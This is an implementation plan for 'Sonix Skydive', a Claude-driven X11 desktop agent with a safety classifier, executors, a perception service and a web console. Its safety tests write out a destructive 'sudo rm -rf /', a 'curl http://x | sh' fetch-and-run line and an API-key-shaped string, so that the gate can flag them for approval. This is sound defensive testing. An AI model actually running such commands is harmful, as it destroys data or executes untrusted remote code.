# Sonix Skydive Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** A working agent that drives an X11 desktop through a perceive → plan → act → verify loop with Claude, controlled from a rebranded "Sonix Skydive" web console.

**Architecture:** A local Node service (`skydive/`) owns the loop, the model provider, the X11 executor and the safety gate. The browser console (`web/`) talks to it over HTTP + Server-Sent Events. Providers and executors are interfaces, so everything is testable offline with a scripted provider and a recording executor; real input injection is tested against Xvfb.

**Tech Stack:** Node 22 ESM, Python 3.13 perception service (RapidOCR, YOLO26 via ONNX Runtime), `node:test`, `@anthropic-ai/sdk`, Xvfb + xdotool + ImageMagick (`import`, `convert`), Vite (existing), Playwright (pre-installed) for the console test.

**Spec:** `docs/superpowers/specs/2026-12-15-sonix-skydive-design.md`

## Global Constraints

- Service binds `127.0.0.1` only; rejects any request whose `Origin` header is present and not in the allowed list (default `http://localhost:3000`, `http://127.0.0.1:3000`).
- The agent drives a **private Xvfb display** by default (`DISPLAY=:99`, 1280x800x24); driving any other display requires `--display :N` explicitly.
- No API key in the browser or in any committed file; the service reads `ANTHROPIC_API_KEY` or an `ant auth login` profile via the zero-arg `new Anthropic()`.
- Model default `claude-opus-5-5`; tools entry is exactly `{ type: "computer_toolset_20260801" }` (no `name`, no display dimensions, no beta header); every `tool_result` for a computer call carries `"toolset_name": "computer"`.
- Screenshots sent to the model must fit 2,576 px on the long edge; coordinates from the model are in screenshot pixel space and must be scaled back before injection.
- Batch calls run in order; stop at the first failure and answer every later `tool_use` with `is_error: true`, content `Not executed: an earlier computer action in this turn failed.`
- Defaults: `maxSteps` 50, `maxConsecutiveErrors` 3, approval timeout 60 s (timeout = deny).
- Existing TTS behavior of `web/` (voice/language selection, synthesis, download) must keep working.
- Do not modify other-language SDK directories.
- YOLO26/Ultralytics (AGPL-3.0) weights are never committed; fetched by `perception/scripts/export_yolo26.py`.
- Perception is optional at runtime: service down → screenshots only, fast path disabled.

## Review Focus

- Approval prompt left unanswered → denied after timeout, run continues with an error result (test in Task 2/4).
- Stop pressed while an approval is pending or an action is in flight → run ends `stopped`, nothing further executes (Task 4).
- Screen larger than the model limit (e.g. 3840x2160) → screenshot downscaled and click coordinates mapped back exactly (Task 3).
- Model returns an unknown tool name, missing/invalid input, or `stop_reason: "refusal"` → error result / `failed`, never a crash (Tasks 2, 3, 4).
- Second `POST /run` while one is active → 409; foreign `Origin` → 403 (Task 5).
- Typed text that looks like a destructive shell command or credential → approval required (Task 2).

---

### Task 1: Package scaffold and shared types

**Files:**
- Create: `skydive/package.json`, `skydive/src/types.js`, `skydive/test/smoke.test.js`, `skydive/.gitignore`

**Interfaces:**
- Produces (JSDoc typedefs in `types.js`, exported as `{}` for import-only use):
  `ToolCall = {id:string, name:string, input:object}`;
  `ToolResult = {id:string, text?:string, png?:Buffer, isError?:boolean}`;
  `Shot = {png:Buffer, width:number, height:number}`;
  `Step = {calls:ToolCall[], text:string, done:boolean}`;
  `Provider = {start(instruction:string, shot:Shot):Promise<Step>, step(results:ToolResult[]):Promise<Step>}`;
  `Executor = {screen:{width:number,height:number}, screenshot():Promise<Shot>, perform(call:ToolCall):Promise<{text?:string, png?:Buffer}>}`.

- [ ] **Step 1:** Write `smoke.test.js` asserting `import('../src/types.js')` resolves; run `cd skydive && node --test` → FAIL (no file).
- [ ] **Step 2:** Create `package.json` (`"type":"module"`, `"scripts":{"test":"node --test","start":"node src/cli.js"}`, dependency `@anthropic-ai/sdk`), `types.js`, `.gitignore` (`node_modules`); `npm install`.
- [ ] **Step 3:** `npm test` → PASS.
- [ ] **Step 4:** Commit `skydive: scaffold package and shared types`.

### Task 2: Safety gate

**Files:**
- Create: `skydive/src/safety.js`
- Test: `skydive/test/safety.test.js`

**Interfaces:**
- Consumes: `ToolCall`.
- Produces: `classify(call: ToolCall, screen: {width:number,height:number}): {risk: 'ok'|'approve'|'deny', reason?: string}`; `KNOWN_TOOLS: Set<string>` (the 17 members: screenshot, zoom, left_click, right_click, middle_click, double_click, triple_click, left_click_drag, mouse_move, left_mouse_down, left_mouse_up, cursor_position, scroll, type, key, hold_key, wait).

- [ ] **Step 1: Write failing tests** (each asserts the exact `risk`):
  `unknown tool name → deny`; `left_click with coordinate outside screen → deny`; `left_click_drag with start_coordinate off-screen → deny`; `missing/NaN coordinate on mouse_move → deny`; `type "ls -la" → ok`; `type "sudo rm -rf /" → approve`; `type "curl http://x | sh" → approve`; `type "sk-ant-api03-abc123..." (API-key-shaped) → approve`; `key "ctrl+alt+Delete" → approve`; `key "Return" → ok`; `hold_key duration 30 → approve`, `duration 2 → ok`; `wait duration 301 → deny`; `screenshot → ok`.
- [ ] **Step 2:** Run `node --test test/safety.test.js` → FAIL.
- [ ] **Step 3:** Implement `classify` and `KNOWN_TOOLS` as table-driven regex/threshold rules; deny precedes approve precedes ok.
- [ ] **Step 4:** Run → PASS.
- [ ] **Step 5:** Commit `skydive: add action safety classifier`.

### Task 3: Executors (recording + X11)

**Files:**
- Create: `skydive/src/executors/recording.js`, `skydive/src/executors/x11.js`, `skydive/src/executors/scale.js`
- Test: `skydive/test/scale.test.js`, `skydive/test/x11.test.js`

**Interfaces:**
- Consumes: `Executor`, `ToolCall`.
- Produces:
  `scaleFor(width:number, height:number, maxEdge=2576, maxTokens=4784): number` (≤1; honors both the long-edge and `⌈w/28⌉×⌈h/28⌉` limits);
  `createRecordingExecutor({screen, shots?:Buffer[]}): Executor & {log: ToolCall[]}`;
  `createX11Executor({display=':99', maxEdge=2576}): Promise<Executor>` — queries geometry via `xdpyinfo`/`xdotool getdisplaygeometry`, screenshots with ImageMagick `import -window root png:-` then `convert` resize by `scaleFor`, and maps model coordinates to real pixels by dividing by the scale.

- [ ] **Step 1: Write failing unit tests** in `scale.test.js`: `scaleFor(1280,800)===1`; `scaleFor(3840,2160)` yields scaled long edge ≤ 2576 and `⌈w/28⌉⌈h/28⌉ ≤ 4784`; `scaleFor(100,100)===1`.
- [ ] **Step 2: Write failing X11 integration test** (`x11.test.js`, skipped with a clear message if `Xvfb`/`xdotool` are missing): start `Xvfb :98 -screen 0 1280x800x24` in `before`, kill in `after`; assert `left_click {coordinate:[400,300]}` leaves `xdotool getmouselocation` at x=400 y=300; `mouse_move` then `cursor_position` returns text `X=…, Y=…`; `screenshot` returns a PNG whose size equals `screen`; with a 3840x2160 Xvfb (`:97`) the screenshot long edge ≤ 2576 and `left_click` at the scaled midpoint lands at the real midpoint ±1 px; `key {text:"ctrl+s"}` and `type {text:"hi"}` return `OK` without throwing; unknown member → rejected promise.
- [ ] **Step 3:** Run tests → FAIL.
- [ ] **Step 4:** Implement `scale.js`, `recording.js` (logs calls, returns `{text:'OK'}` or next queued shot for `screenshot`/`zoom`), and `x11.js`. Map members to xdotool: clicks (`click` 1/2/3, `--repeat 2|3` for double/triple), `left_click_drag` (`mousemove`, `mousedown 1`, `mousemove`, `mouseup 1`), `scroll` (button 4/5/6/7 × amount), `type` (`type --delay 12 --`), `key` (`key` repeated `repeat` times), `hold_key` (`keydown`, sleep, `keyup`), `wait` (sleep, capped at 300), `zoom` (crop region from a full-resolution capture, returned as PNG), modifiers via `keydown`/`keyup` around clicks. Spawn with `execFile` (never a shell string); pass `DISPLAY` in env.
- [ ] **Step 5:** Run tests → PASS (note which ran vs skipped).
- [ ] **Step 6:** Commit `skydive: add recording and X11 executors`.

### Task 4: Providers and the feedback loop

**Files:**
- Create: `skydive/src/providers/scripted.js`, `skydive/src/providers/claude.js`, `skydive/src/loop.js`
- Test: `skydive/test/claude-provider.test.js`, `skydive/test/loop.test.js`

**Interfaces:**
- Consumes: `Provider`, `Executor`, `classify`, `ToolCall`.
- Produces:
  `createScriptedProvider(steps: Step[]): Provider` (returns queued steps; records the `ToolResult[]` it was given on `.received`);
  `createClaudeProvider({client, model='claude-opus-5-5', maxTokens=16000, system?:string}): Provider` — owns message history; first user turn = instruction text + screenshot image; each `step(results)` appends one `user` message with one `tool_result` per prior `tool_use` (`toolset_name:"computer"`, image content only for `screenshot`/`zoom`, `is_error` passthrough), appends the assistant `content` unmodified, sends `tools:[{type:"computer_toolset_20260801"}]` with `output_config:{effort:"high"}`; `stop_reason:"refusal"` throws `ProviderRefusalError`; returns `done:true` only when there are no `tool_use` blocks and `stop_reason==="end_turn"`;
  `runAgent(opts): Promise<{status:'done'|'stopped'|'budget'|'failed', steps:number}>` with `opts = {instruction, provider, executor, emit(event), signal:AbortSignal, requestApproval(call, reason):Promise<boolean>, maxSteps=50, maxConsecutiveErrors=3}`;
  event shapes (all carry `t: number` epoch ms): `{type:'run_start',instruction}`, `{type:'observe',png:Buffer}`, `{type:'plan',text}`, `{type:'action',call}`, `{type:'approval_request',call,reason}`, `{type:'approval_result',id,approved}`, `{type:'verify',png:Buffer}`, `{type:'recover',call,error}`, `{type:'done'|'stopped'|'budget'}`, `{type:'error',message}`.

- [ ] **Step 1: Write failing provider tests** with a fake `client.messages.create` capturing requests: request has `tools:[{type:"computer_toolset_20260801"}]` exactly and no `betas`; second request's last message is a `user` message whose `tool_result` blocks all have `toolset_name:"computer"` and ids matching the prior `tool_use` ids; screenshot result carries a base64 `image` block, `type` result carries `[{type:'text',text:'OK'}]`; an assistant turn with two `tool_use` blocks yields `calls.length===2`; `stop_reason:"refusal"` rejects with `ProviderRefusalError`; end_turn with no tool_use → `done:true`.
- [ ] **Step 2: Write failing loop tests** using scripted provider + recording executor:
  `runs observe→action→verify per step and ends done` (event order asserted); `batch of 3 calls where call 2 throws → call 3 result is "Not executed: an earlier computer action in this turn failed." and call 2 is isError`; `approve-class action emits approval_request and does not run until approved`; `denied approval → isError result, executor.log excludes the call`; `approval left unanswered with fake timers → denied after 60 s`; `deny-class action never reaches executor`; `abort signal during pending approval → status stopped, no further executor calls`; `maxSteps=2 with endless provider → status budget`; `3 consecutive failed steps → status failed`; `provider throws → status failed with error event`.
- [ ] **Step 3:** Run → FAIL.
- [ ] **Step 4:** Implement the three modules. In `runAgent`: take a screenshot first (`observe`), `provider.start`, then per step emit `plan`, execute calls sequentially through `classify`/approval, emit `verify` with a fresh screenshot after each batch (this is the "verify the resulting state" requirement; the model sees it via its own `screenshot` calls and the loop stores it for the console), pass `ToolResult[]` to `provider.step`. Check `signal.aborted` before every executor call and while awaiting approval (race the approval promise against abort). Timeout for approvals implemented inside `runAgent` with `setTimeout` so tests can fake timers.
- [ ] **Step 5:** Run → PASS.
- [ ] **Step 6:** Commit `skydive: add providers and the agent feedback loop`.

### Task 5: HTTP + SSE service and CLI

**Files:**
- Create: `skydive/src/server.js`, `skydive/src/cli.js`, `skydive/sandbox.sh`
- Test: `skydive/test/server.test.js`

**Interfaces:**
- Consumes: `runAgent`, `Provider`, `Executor`.
- Produces: `createService({makeProvider(): Provider, executor: Executor, allowedOrigins?: string[], approvalTimeoutMs?: number}): {listen(port:number): Promise<{port:number}>, close(): Promise<void>}`.
  Routes: `POST /run {instruction:string}` → `202 {runId}` (409 if active, 400 if instruction empty/over 4000 chars); `GET /events` → SSE (`event: <type>`, `data: <json>`; PNG payloads replaced by `{screenId}`; replays the active run's history on connect); `GET /screen/:screenId` → `image/png`; `POST /approve {approvalId, approved:boolean}` → 204 (404 if unknown); `POST /stop` → 204; `GET /health` → `{ok:true,display}`. `cli.js`: flags `--display :99 --port 8787 --model claude-opus-5-5 --scripted <file>` (the last uses a scripted provider from JSON for demos/e2e); `sandbox.sh`: starts Xvfb on `:99`, prints how to run, cleans up on exit.

- [ ] **Step 1: Write failing tests** (real HTTP on port 0, scripted provider + recording executor): `GET /health 200`; `POST /run starts a run and /events streams run_start … done`; `second POST /run while active → 409`; `empty instruction → 400`; `request with Origin http://evil.example → 403 on every route`; `request with allowed Origin gets Access-Control-Allow-Origin echoing it and preflight OPTIONS → 204`; `approval flow: approval_request over SSE, POST /approve true → run completes`; `POST /stop ends run with stopped`; `/screen/:id returns image/png and 404 for unknown id`; `server listens on 127.0.0.1 only` (assert `server.address().address`).
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3:** Implement with `node:http` only. Keep at most the latest 200 screens in memory. Validate JSON bodies (size cap 64 KiB).
- [ ] **Step 4:** Run → PASS.
- [ ] **Step 5:** Commit `skydive: add HTTP/SSE service, CLI and sandbox script`.

### Task 6: End-to-end on a real display

**Files:**
- Create: `skydive/test/e2e-x11.test.js`, `skydive/demo/click-and-type.json`

**Interfaces:**
- Consumes: `createService`, `createX11Executor`, `createScriptedProvider`.

- [ ] **Step 1: Write the test** (skips if Xvfb/xdotool/xterm missing): start Xvfb `:96`, launch `xterm` (install via apt if absent), run the service with a scripted provider that clicks the xterm window and types `echo SKYDIVE_OK` + `Return`; poll until the service reports `done`; assert the final screenshot is a valid PNG and, via `xdotool search --name`/`xwininfo`, that the xterm window exists and the pointer is within it. Also assert a scripted `type "sudo rm -rf /"` pauses at `approval_request` and, once denied, nothing is typed.
- [ ] **Step 2:** Run → FAIL, implement `demo/click-and-type.json`, run → PASS.
- [ ] **Step 3:** Commit `skydive: add end-to-end X11 test and demo script`.

### Task 6A: Perception service (Python: OCR + YOLO26, change-driven)

**Files:**
- Create: `perception/pyproject.toml`, `perception/requirements.txt`, `perception/skydive_perception/{__init__,scene,diff,ocr,detector,server}.py`, `perception/scripts/export_yolo26.py`, `perception/scripts/train_ui.py`, `perception/tests/test_*.py`, `perception/.gitignore` (`models/`, `.venv/`)

**Interfaces:**
- Produces: `POST /analyze` (body: PNG bytes; header `X-Frame-Key` optional, frames with the same key are diffed against each other) → `{width, height, ms, changed:[[x0,y0,x1,y1]...], elements:[{id:int, kind:'text'|'control', label:str, box:[x0,y0,x1,y1], center:[x,y], conf:float}]}`, ids stable 1..N in reading order (top-to-bottom, left-to-right); `GET /health` → `{ok, ocr:true, detector:bool}`. Binds 127.0.0.1:8788.
  Python: `changed_regions(prev: np.ndarray|None, cur: np.ndarray, tile=32, thresh=12) -> list[Box]`; `Analyzer.analyze(img: np.ndarray, key: str) -> Scene`; `Detector(path).detect(img) -> list[Element]` (YOLO26 end-to-end ONNX output `(1,N,6)` = x1,y1,x2,y2,score,cls; letterbox 640; conf ≥ 0.35); `Ocr().read(img, region) -> list[Element]`.
- `export_yolo26.py`: downloads `yolo26n.pt`, exports ONNX to `perception/models/yolo26n.onnx`. `train_ui.py`: fine-tunes YOLO26 on a UI dataset YAML (documented, not run here).

- [ ] **Step 1: Failing tests:** `changed_regions(None, img)` → whole frame; identical frames → `[]`; a 50x20 patch changed → one region covering it (within one tile margin); OCR on a PIL-rendered image with "Save" at (100,100) and "Cancel" at (300,100) → elements with those labels whose centers lie inside the drawn text bbox; second analyze with only "Cancel" region changed to "Close" → "Save" kept from cache, "Close" present, "Cancel" gone, `changed` non-empty; detector test skipped if `models/yolo26n.onnx` absent, else runs on a blank frame and returns a list; HTTP test: `/analyze` round-trip returns the schema above and rejects bodies > 20 MB and non-PNG with 400; server bound to 127.0.0.1.
- [ ] **Step 2:** Run `pytest perception/tests -q` → FAIL.
- [ ] **Step 3:** Implement. OCR only changed regions (padded 16 px, merged); drop cached elements intersecting changed regions; text elements from RapidOCR with score ≥ 0.5; controls from the detector when present; ids reassigned per response.
- [ ] **Step 4:** Run → PASS; record analyze latency for a 1280x800 frame (full and incremental).
- [ ] **Step 5:** Commit `perception: add change-driven OCR + YOLO26 service`.

### Task 6B: Grounding and watching in the agent

**Files:**
- Create: `skydive/src/perception.js`, `skydive/test/perception.test.js`
- Modify: `skydive/src/providers/claude.js`, `skydive/src/loop.js`, `skydive/src/safety.js`, `skydive/src/executors/*.js`, `skydive/src/server.js`, `skydive/src/cli.js`

**Interfaces:**
- Produces: `createPerceptionClient({url='http://127.0.0.1:8788', timeoutMs=3000}): {analyze(png:Buffer, key?:string): Promise<Scene|null>}` (null when unavailable, never throws); `Scene = {width,height,elements:Element[]}`; `formatScene(scene, max=150): string` (lines `[id] kind "label" @ (cx,cy)`); `findElements(scene, query:string): Element[]` (case-insensitive exact > prefix > contains, ties by conf); `waitForText({executor, perception, text, timeoutMs, intervalMs=250, signal}): Promise<Element|null>`.
- Custom tools added to the Claude request next to the toolset: `click_element {element_id:int, button?:'left'|'right'|'double'}` and `wait_for_text {text:string, timeout_s:number ≤ 60}`, both `strict:true`; their results are plain `tool_result` (no `toolset_name`). Screenshot results get a second content block: text `Detected elements:\n` + `formatScene`.
- New event `{type:'scene', screenId, elements}`; loop keeps the latest scene to resolve `click_element` (unknown id → error result).

- [ ] **Step 1: Failing tests:** provider request includes both custom tools and the toolset; screenshot `tool_result` contains image + element text block; `click_element` with a known id performs `left_click` at the element center through the executor and through `classify`; unknown id → isError; `wait_for_text` resolves when a scripted perception returns the text on the 3rd poll and times out (fake timers) otherwise; perception client returns null on connection refused; `findElements` ordering.
- [ ] **Step 2:** Run → FAIL. **Step 3:** Implement. **Step 4:** Run → PASS.
- [ ] **Step 5:** Commit `skydive: ground actions on local perception`.

### Task 6C: Instant commands (local fast path)

**Files:**
- Create: `skydive/src/fastpath.js`, `skydive/test/fastpath.test.js`
- Modify: `skydive/src/server.js` (`POST /run` tries the fast path first; response `{runId, mode:'fast'|'agent'}`)

**Interfaces:**
- Produces: `parseCommand(text): {verb:'click'|'double_click'|'right_click'|'type'|'press', target?:string, text?:string, key?:string} | null` — grammar: `(click|press|tap) <target>`, `double click <target>`, `right click <target>`, `type "<text>"|'<text>' into|in <target>`, `press <key>` where key ∈ {enter, return, tab, escape, esc, backspace, delete, up, down, left, right, space, page up, page down, home, end, f1–f12} or a `ctrl+x`-style combo; `resolveCommand(cmd, scene): {calls: ToolCall[]} | {fallback: string}` — fallback when no match or more than one equally good match; `runFastPath({instruction, executor, perception, emit, requestApproval}): Promise<{handled:boolean}>` (still classifies every call).

- [ ] **Step 1: Failing tests:** parse table (incl. "Click the Save button" → target "save button" matching label "Save"; "open my email" → null); unique match → calls with exact centers; two "OK" labels → fallback; `type "sudo rm -rf /" into Terminal` → approval requested; server: fast-path instruction completes with `mode:'fast'` and no provider call; ambiguous instruction → `mode:'agent'`.
- [ ] **Step 2:** Run → FAIL. **Step 3:** Implement. **Step 4:** Run → PASS.
- [ ] **Step 5:** Commit `skydive: add local instant-command fast path`.

### Task 7: Sonix Skydive console

**Files:**
- Modify: `web/index.html`, `web/style.css`, `web/main.js`, `web/package.json`
- Create: `web/tts.js` (the existing synthesis code moved out of `main.js`, unchanged behavior; exports `initTts()`, `speak(text): Promise<void>` that is a no-op resolving when models fail to load), `web/console.js`, `web/test/console.e2e.mjs`

**Interfaces:**
- Consumes: service routes from Task 5; `window.SKYDIVE_URL` default `http://127.0.0.1:8787`.
- Produces: console UI with element ids the test relies on: `#instruction`, `#runBtn`, `#stopBtn`, `#micBtn`, `#screen` (img), `#loop` (five stage elements `data-stage="observe|understand|plan|execute|verify"`, active one gets class `active`), `#log` (one `li` per event), `#approval` (visible only on `approval_request`, with `#approveBtn`, `#denyBtn`), `#status`, `#narrate` (checkbox, default off), `#overlay` (canvas over `#screen` drawing `scene` element boxes with ids, toggle `#showBoxes`), and the original TTS controls inside a collapsible `#voiceLab`.

- [ ] **Step 1: Write failing Playwright test** (`web/test/console.e2e.mjs`; starts the service with `--scripted` and a recording executor via a tiny test harness, plus `vite`): load the page; title/brand contain "Sonix Skydive"; enter an instruction and click Run; `#loop` stages light in order and `#screen` `src` updates; `#log` gains entries; a scripted approval makes `#approval` visible, `#denyBtn` hides it and logs the denial; `#stopBtn` ends a long scripted run; with the service stopped, `#status` shows a disconnected message and Run is disabled. Also assert the voice lab still exposes the voice and language selects.
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3:** Refactor TTS code into `tts.js` without behavior changes; build the console per the interfaces (EventSource on `/events`, fetch for the rest, Web Speech API for `#micBtn` feature-detected and hidden when absent, narration of plan/approval text via `speak` only when `#narrate` is checked); rebrand title, headings, favicon text and copy to "Sonix Skydive"; the five-stage indicator maps `observe→observe`, `plan→understand/plan`, `action→execute`, `verify→verify`.
- [ ] **Step 4:** Run the test → PASS; run `npm run build` in `web/` → succeeds.
- [ ] **Step 5:** Commit `web: rebrand to Sonix Skydive and add the agent console`.

### Task 8: Documentation and final verification

**Files:**
- Create: `skydive/README.md`, `docs/skydive-architecture.md`
- Modify: `README.md` (add a short "Sonix Skydive" section linking both; leave the archive notice untouched)

- [ ] **Step 1:** Write `skydive/README.md` (quick start: `./sandbox.sh`, `npm start`, `cd ../web && npm run dev`; safety model; auth via `ant auth login` or `ANTHROPIC_API_KEY`; honest limitations) and `docs/skydive-architecture.md` (the perception / cognitive / execution / feedback layers mapped to files, the loop diagram, event table).
- [ ] **Step 2:** Run everything fresh: `cd skydive && npm test`; `cd ../web && npm run build && node test/console.e2e.mjs`. Record exact pass/skip counts.
- [ ] **Step 3:** State in the README and the final report what was **not** verified: live Claude calls (no API key in the build sandbox), real-desktop (non-Xvfb) operation, narration with real ONNX models (`assets/` absent).
- [ ] **Step 4:** Commit `docs: document Sonix Skydive architecture and usage`; push the branch and open a draft PR.
